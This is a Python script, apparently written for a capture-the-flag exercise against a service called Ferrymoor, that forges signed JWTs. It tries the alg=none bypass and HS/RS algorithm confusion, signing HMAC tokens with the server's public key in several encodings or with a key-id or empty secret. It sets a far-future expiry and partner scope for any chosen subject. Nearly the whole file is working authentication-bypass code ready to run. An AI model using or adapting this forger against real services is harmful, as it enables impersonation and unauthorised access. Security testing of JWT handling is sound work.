#!/usr/bin/env python3
"""Forge Ferrymoor partner JWTs for algorithm-confusion / alg=none / weak-key testing.
Usage: forge.py <alg> <sub> <secret_mode> [key_pem_file]
  alg: none | HS256 | HS384 | HS512 | RS256
  secret_mode (for HS*): pem | pem_nonl | der | pubder_b64 | key_id | empty
Prints the forged token on stdout. No third-party libs.
"""
import sys, base64, json, hmac, hashlib

def b64url(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

def load_pem(path):
    with open(path) as f:
        return f.read()

def der_from_pem(pem: str) -> bytes:
    body = "".join(l for l in pem.splitlines() if not l.startswith("-----"))
    return base64.b64decode(body)

def main():
    alg = sys.argv[1]
    sub = sys.argv[2]
    mode = sys.argv[3] if len(sys.argv) > 3 else "pem"
    pem_path = sys.argv[4] if len(sys.argv) > 4 else "/tmp/argus_ctf_ferrymoor/pub.pem"

    header = {"alg": alg, "kid": "fm-partner-f", "typ": "JWT"}
    payload = {"exp": 9999999999, "iat": 1797872467, "scope": "partner", "sub": sub}
    signing_input = (b64url(json.dumps(header, separators=(",", ":")).encode()) + "." +
                     b64url(json.dumps(payload, separators=(",", ":")).encode())).encode()

    if alg == "none":
        sig = b""
    elif alg.startswith("HS"):
        pem = load_pem(pem_path)
        if mode == "pem":
            secret = pem.encode()
        elif mode == "pem_nonl":
            secret = "".join(l for l in pem.splitlines() if not l.startswith("-----")).encode()
        elif mode == "der":
            secret = der_from_pem(pem)
        elif mode == "pubder_b64":
            secret = base64.b64encode(der_from_pem(pem))
        elif mode == "key_id":
            secret = b"fm-partner-f"
        elif mode == "empty":
            secret = b""
        else:
            secret = pem.encode()
        algo = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}[alg]
        sig = hmac.new(secret, signing_input, algo).digest()
    else:
        # RS256 would need private key; not used for confusion tests
        sig = b""

    token = signing_input.decode() + ("." + b64url(sig) if alg != "none" else ".")
    print(token)

if __name__ == "__main__":
    main()